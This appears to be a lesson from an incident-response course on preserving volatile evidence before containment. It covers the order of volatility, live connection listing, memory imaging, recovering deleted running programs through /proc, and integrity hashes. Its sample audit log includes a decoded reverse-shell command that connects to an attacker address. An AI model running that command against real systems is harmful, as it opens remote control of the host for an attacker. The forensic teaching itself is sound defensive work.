## Before You Touch It: Volatile Evidence

### Advance Organizer

**Domain position:** detect → declare → **preserve what is about to vanish** → contain → eradicate → recover.

**Problem:** the actions that feel like stopping an attack (killing a process, rebooting, powering off) also destroy facts you need to reconstruct the timeline and root cause.

| Prior unit | One-line refresher |
| --- | --- |
| Response phases and declaring an incident | The incident is declared, a lead is named, and the response is moving toward containment. |
| Names lie | `comm` and `argv` are names a process can change; the executable (`exe`) and its file hash are harder to fake. |
| Web service to reverse shell | An exploited service starts a shell whose input and output are wired to a network connection the attacker controls. |

**Terms used below**

| Term | Meaning |
| --- | --- |
| RAM (working memory) | Hardware holding the code and data of running programs. Its contents are lost when power is removed. |
| Kernel | The core of the operating system, which manages processes, memory, files and networking. |
| `/proc` | A folder the kernel generates on demand to describe running processes. It is not stored on disk. |
| File descriptor | A numbered handle a process holds on an open file or network connection. |
| Memory-backed folder | A folder that lives in RAM instead of on disk, such as `/dev/shm` or `/run`. |

> [!question] Entry Prediction  
> It is 14:07 UTC. An alert says the web service on `web-01` started a shell. A teammate says, "Power it off now." Which of these can you still learn **after** power-off?
>
> - **A.** That the web service started a shell.
> - **B.** The contents of a program the attacker ran and then deleted.
> - **C.** Which process owns a connection that appears in network logs but has no host sensor event.
> - **D.** Cloud API calls made from the attacker's address using the host's role.

> [!check]- Answer & Why  
> **A and D: yes. B and C: no.**
>
> A and D were recorded as events and already sent somewhere else. B and C are *current state*: they exist only while the machine keeps running. A log tells you what was recorded. It does not hold a copy of the machine.

### Intuition to Formalism (Concreteness Fading)

#### Concrete: what the logs hold

Records are trimmed. The host is `10.0.4.17`.

```text
# auditd: web service (PID 1312) starts a shell
type=SYSCALL msg=audit(1798120927.412:9011): syscall=59 success=yes ppid=1312 pid=4188 auid=4294967295 uid=33 comm="bash" exe="/usr/bin/bash"
type=EXECVE msg=audit(1798120927.412:9011): argc=3 a0="bash" a1="-c" a2=<hex; decodes to: bash -i >& /dev/tcp/203.0.113.44/443 0>&1>

# eBPF sensor
{"ts":"2026-12-24T14:02:07.431Z","event":"tcp_connect","pid":4188,"comm":"bash","dst":"203.0.113.44","dport":443}

# auditd: the shell runs a dropped program (14:03:50 UTC)
type=SYSCALL msg=audit(1798121030.088:9040): syscall=59 success=yes ppid=4188 pid=4203 uid=33 comm="kw" exe="/tmp/.cache/kw"

# egress flow metadata (contents encrypted or not captured)
{"first":"2026-12-24T14:02:07Z","src":"10.0.4.17:51122","dst":"203.0.113.44:443","bytes_out":48210,"bytes_in":2311}
{"first":"2026-12-24T14:03:52Z","src":"10.0.4.17:40518","dst":"198.51.100.23:8443","bytes_out":9120,"bytes_in":744}

# cloud audit log
{"eventTime":"2026-12-24T14:06:31Z","eventName":"ListBuckets","userIdentity":{"type":"AssumedRole","arn":".../assumed-role/web-app/i-0a1b2c3d"},"sourceIPAddress":"203.0.113.44"}
```

The eBPF sensor dropped the connect event for the second connection. The flow record shows that the host talked to `198.51.100.23`, but not **which process** did.

#### Representational: logged versus live-only

Solid lines are supported by logs stored off the host. Dashed lines can be established only from the live host.

```mermaid
flowchart TD
    W["Web service, PID 1312"] -->|"exec logged"| B["bash, PID 4188"]
    B -->|"exec logged"| K["kw, PID 4203"]
    B -->|"connect logged"| C1["203.0.113.44:443"]
    K -.->|"owner known only live"| C2["198.51.100.23:8443"]
    K -.-> X["Program contents after file deletion"]
    B -.-> Y["Shell memory: built-in commands typed"]
```

A **shell built-in** (such as `cd` or `echo`) runs inside the shell without starting a new program, so it produces no `execve` record.

#### What each action destroys

| Evidence | Kill the attacker's process | Reboot | Power off or stop |
| --- | --- | --- | --- |
| Live connections | Gone once no process holds them | Gone | Gone |
| Process details: parent, open files, environment | Gone for that process; its children get a new parent | Gone | Gone |
| Process memory | Gone for that process | Gone | Gone |
| Deleted program that is still running | Gone if nothing else holds it | Gone | Gone |
| Memory-backed folders | Kept | Gone | Gone |
| Files on disk | Kept | Mostly kept; startup writes new data, may clear `/tmp`, and reruns persistence | Mostly kept; some cloud VMs erase temporary local disks |
| Logs already sent off the host | Kept | Kept | Kept |

#### Abstract: the invariant

**Order of volatility** is the ranking of evidence by how soon it disappears. Collect the shortest-lived first.

| Rank | Evidence | What ends it |
| --- | --- | --- |
| 1 | Connections and process state | Any moment: a process exits or a connection closes |
| 2 | RAM contents | Exit, reboot, power loss, or reuse of the memory |
| 3 | Memory-backed and temporary folders | Reboot, cleanup jobs, the attacker |
| 4 | Files and logs on disk | Overwriting, deletion, tampering |
| 5 | Logs held off the host | End of the retention period (how long they are kept) |

The rule: each item survives only if

$$
t_{\text{capture}} < t_{\text{loss}}
$$

You control $t_{\text{loss}}$ for any loss that your own kill or reboot would cause. Capture before you cause it.

### First-Principles Mechanism & Misconceptions

#### Why the state vanishes

- **Process exit:** the kernel reclaims the process's memory, closes its file descriptors, and removes its `/proc` entry.
- **Deleted files:** deleting a file removes its name. The contents remain while a process still holds the file, including the program it is running. After the last holder exits, the disk space is free to be reused.
- **Power loss:** RAM and everything stored only in it is lost.

#### Memory and live-connection capture

**Live-connection capture** saves the current connection table with the process that owns each entry. **Memory capture** copies RAM into a file, called a memory image, for later analysis.

| Question | Live listing and `/proc` | Memory image |
| --- | --- | --- |
| Speed | Seconds | Minutes or less, depending on RAM size |
| Gives | Readable answers immediately | Raw material: code, keys, typed text, hidden processes |
| Weakness | A tampered tool or kernel can lie | Needs analysis tools; can fail to run |

A 16 GB host written at 200 MB/s takes $16{,}000 / 200 = 80$ seconds. A connection can open or close within that time, so this unit's default is to take the seconds-long listings first. Some teams image memory first to disturb it less. Both approaches capture everything volatile before stopping anything.

#### Evidence integrity hash

An **evidence integrity hash** is a file hash computed as soon as a piece of evidence is written, and recorded with the time, operator and command. Recomputing it later shows whether the file changed.

This uses the same calculation as the program hash from "Names lie", but answers a different question: not "which program is this?" but "is this still the file I collected?"

| Claim | Does a matching hash support it? |
| --- | --- |
| The file has not changed since the hash was recorded | Yes, if the record itself was protected |
| The capture is complete and accurate | No |
| Nothing was altered before the capture | No |
| Two memory images of one host should match | No: RAM changes constantly, so different hashes are expected |

Keep a copy of the hash away from the evidence, for example in the incident ticket. Someone who can rewrite both the file and its only hash can hide a change.

#### Worked example: capturing `web-01`

```mermaid
flowchart TD
    S["Prepare evidence drive and capture note"] --> A["1. Connections and process list"]
    A --> B["2. Per-process details and running program"]
    B --> C["3. Memory image"]
    C --> D["4. Memory-backed and temporary folders"]
    D --> G["Volatile evidence is now held"]
    G --> E["5. Disk files and local logs"]
```

**Step 0: prepare.** Attach a separate drive at `/mnt/evidence`, holding your own copies of the tools. Note host, operator and UTC time.

*Why:* writing to the suspect disk can overwrite deleted data, and a root attacker may have replaced the host's own tools.

**Step 1: connections and processes.**

```bash
cd /mnt/evidence
ss -tunap > web01-ss.txt        # TCP and UDP, numeric, with owning process
sha256sum web01-ss.txt | tee -a manifest.sha256
TZ=UTC ps -eo pid,ppid,user,lstart,comm,args > web01-ps.txt
sha256sum web01-ps.txt | tee -a manifest.sha256
```

Relevant output, trimmed:

```text
ESTAB 10.0.4.17:51122 203.0.113.44:443   users:(("bash",pid=4188,fd=1))
ESTAB 10.0.4.17:40518 198.51.100.23:8443 users:(("kworker/u8:1",pid=4203,fd=3))
```

*Why:* this resolves the unknown owner. PID 4203 ran as `kw` in the exec record and has since renamed itself to look like a kernel worker. PID plus start time ties both records to one process.

**Step 2: per-process details.**

```bash
P=4203
ls -l /proc/$P/exe /proc/$P/cwd /proc/$P/fd > web01-4203-links.txt
cp /proc/$P/exe web01-4203.bin
tr '\0' '\n' < /proc/$P/environ > web01-4203-env.txt
sha256sum web01-4203* | tee -a manifest.sha256
```

The `exe` link reads `/tmp/.cache/kw (deleted)`.

*Why:* the file name is gone, but the running process still holds the program, so `cp` recovers it. `environ` records the environment the process started with, which may contain stolen or exposed secrets. Restrict access to it.

**Step 3: memory image.** This example uses AVML, a Linux memory capture tool.

```bash
./avml web01.mem
sha256sum web01.mem | tee -a manifest.sha256
```

*Why:* it preserves what the listings cannot, such as data inside the shell and the program. The system keeps running during capture, so the image is not a picture of one instant.

**Step 4: short-lived folders.** Copy attacker-related contents of `/dev/shm`, `/run` and `/tmp`, hashing each copy. Run `findmnt /tmp` to see whether `/tmp` is memory-backed on this host.

**Step 5: disk and logs.** Copy scheduled tasks, service definitions, SSH keys and local logs. Some hosts keep the system journal only in memory; if so, collect it in step 4.

**Result:** the connection owner, the deleted program and the memory contents now exist independently of `web-01`. The attacker may still be connected during these minutes; ways to limit them on the host come in the next unit.

#### Boundary conditions

- **Active destruction:** if a process is mass-deleting or encrypting data, stopping the damage may come before capture. Note what evidence you gave up and why.
- **Capture failure:** kernel security settings or an incompatible tool can block imaging. Keep the listings and `/proc` copies, and write a gap statement for memory.
- **Your footprint:** every command you run uses memory and creates log events. The capture note separates your activity from the attacker's.

#### Misconception: "Kill it or power it off first"

> [!question] Predict  
> You run `kill -9 4188` to end the reverse shell before capturing anything. Is the intrusion over, and what did you lose?

> [!check]- Answer & Why  
> **Refute:** not necessarily over, and evidence is gone.
>
> - `kw` (PID 4203) is a separate process with its own connection. It keeps running.
> - `kw` gets a new parent, so the live process tree no longer links it to the shell. Only the exec log still does.
> - The shell's memory, including anything typed that started no program, is lost.
> - The cloud calls from `203.0.113.44` use credentials the attacker already holds. Killing a process on `web-01` does not take that copy away.
> - Any scheduled task or service the attacker added can start the shell again.
>
> **Repair:** capture volatile state first, then act against *every* route the evidence reveals. Killing one process removes one symptom and part of your view.

#### Misconception: "Our logs already have everything"

Logs hold the events that your rules selected, that the sensor did not drop, and that reached storage. Here they showed two destinations but could not tie the second to a process, and they held no copy of `kw`. Adding log volume does not turn event records into a copy of memory.

#### Faded example: `db-02`

> [!question] Complete the capture plan  
> `ps` shows PID 771 running `python3 /dev/shm/u.py`. The folder `/dev/shm` is empty. `ss` shows PID 771 connected to `192.0.2.80:443`.
>
> Steps 1 (`ss`) and 2 (`ps`) are done and hashed. You answer the rest:
>
> 1. Will `cp /proc/771/exe` recover `u.py`?
> 2. Which capture gives the best remaining chance of recovering it?
> 3. A teammate says, "It was in `/dev/shm`, so a reboot cleans it up." What is wrong?
> 4. What do you do immediately after writing `db02.mem`?

> [!check]- Answer & Why
>
> 1. **No.** It copies the Python interpreter, the program actually executing. The script name in `argv` is data handed to that interpreter. Still check `/proc/771/fd`, but Python usually closes a script after reading it.
> 2. **The memory image.** The script's text or compiled form may remain in RAM. Recovery is possible, not guaranteed.
> 3. A reboot destroys the memory and the connection ownership. It does not remove whatever launched the script, which could recreate it.
> 4. Hash it (`sha256sum db02.mem | tee -a manifest.sha256`) and copy that line off the drive. This fixes the point from which later changes are detectable.

### Contrasting Cases

|  | Code injected into a running web server | Planted scheduled task, no attacker process found | **Non-example:** stolen cloud key used from the attacker's own machine |
| --- | --- | --- | --- |
| Main evidence | RAM of a legitimate process | Files and logs on disk | Cloud provider's audit log |
| Does `exe` look suspicious? | No: the program file is genuine | Not applicable | Not applicable |
| Lost on restarting the service | The injected code | The task file remains | Nothing |
| Lost on power-off | The injected code and connections | Mostly nothing about the task itself | Nothing |
| First capture | Connections, then memory | Verify live state, then copy the task and logs | Preserve the relevant log records |

"Injected" means code written directly into a running process's memory. The middle case still requires a live check, because "no attacker process" is a finding to verify. The non-example has no host of yours to capture.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Why can you copy a running program after its file was deleted, and why does that stop working after the process is killed?

> [!check]- Answer & Why  
> Deletion removes the file's name. The running process still holds its contents, reachable through `/proc/<pid>/exe`. When the last holder exits, the `/proc` entry disappears and the disk space can be reused.

> [!question] 2. Discrimination  
> A memory image hash recorded at 14:09 matches when recomputed a week later. A colleague says, "This proves the attacker never tampered with the machine's memory." Evaluate.

> [!check]- Answer & Why  
> **Wrong.** It shows that the image file is unchanged since 14:09, assuming the hash record was protected. It says nothing about what happened in RAM before or during capture, or whether the capture tool was deceived.

> [!question] 3. Novel transfer  
> A cloud VM with 32 GB of RAM is sending data to an unknown address. It has a temporary local disk. A teammate proposes stopping the VM because "the main disk is kept, so nothing is lost." Imaging runs at 200 MB/s. State what would be lost and order your captures.

> [!check]- Answer & Why  
> **Lost:** RAM, connections and their owners, process details, deleted programs still running, memory-backed folders, and the temporary local disk.
>
> **Order:** connections and processes, then per-process details and running programs, then memory ($32{,}000 / 200 = 160$ seconds), then memory-backed folders and temporary storage, hashing each file as it is written. Write to storage that survives the stop. Disk files and off-host logs can follow.
>
> If the outgoing data is causing serious harm right now, 160 seconds has a real cost. Skipping the image can then be defensible, but it is a stated loss, not "nothing".

> [!question] 4. Spiral link  
> A live listing shows `[kworker/3:2]`, whose parent is a `bash` process. The eBPF log has no connect event for it. Can you dismiss it as a harmless kernel thread with no network activity?

> [!check]- Answer & Why  
> **No, on both counts.** The bracketed name is self-reported. A real kernel thread is a child of `kthreadd` (PID 2) and has no program file behind its `exe` link, so a `bash` parent is a strong warning. A missing sensor event may be a drop or coverage gap. Check `ss -tunap` and `/proc/<pid>/exe` while the process is alive.

### Retention Anchors

**Primitives**

- **Order of volatility:** capture what disappears soonest.
- **Live capture:** who is connected, from which process.
- **Memory capture:** the contents that event logs never recorded.
- **Integrity hash:** unchanged since hashed, and nothing more.

**Causal edges**

- Process exit → memory, handles and `/proc` entry gone.
- Deleted program + last holder exits → recovery through `/proc` gone.
- Reboot → volatile state gone, persistence runs again.
- Capture → copy off the suspect disk → hash → record the hash separately.

**Refuted**

- "Kill or power off first": it destroys evidence and can leave other attacker routes active.
- "Logs have everything": events are not machine state.
- "A matching hash proves the evidence is true": it proves only that the file is unchanged.
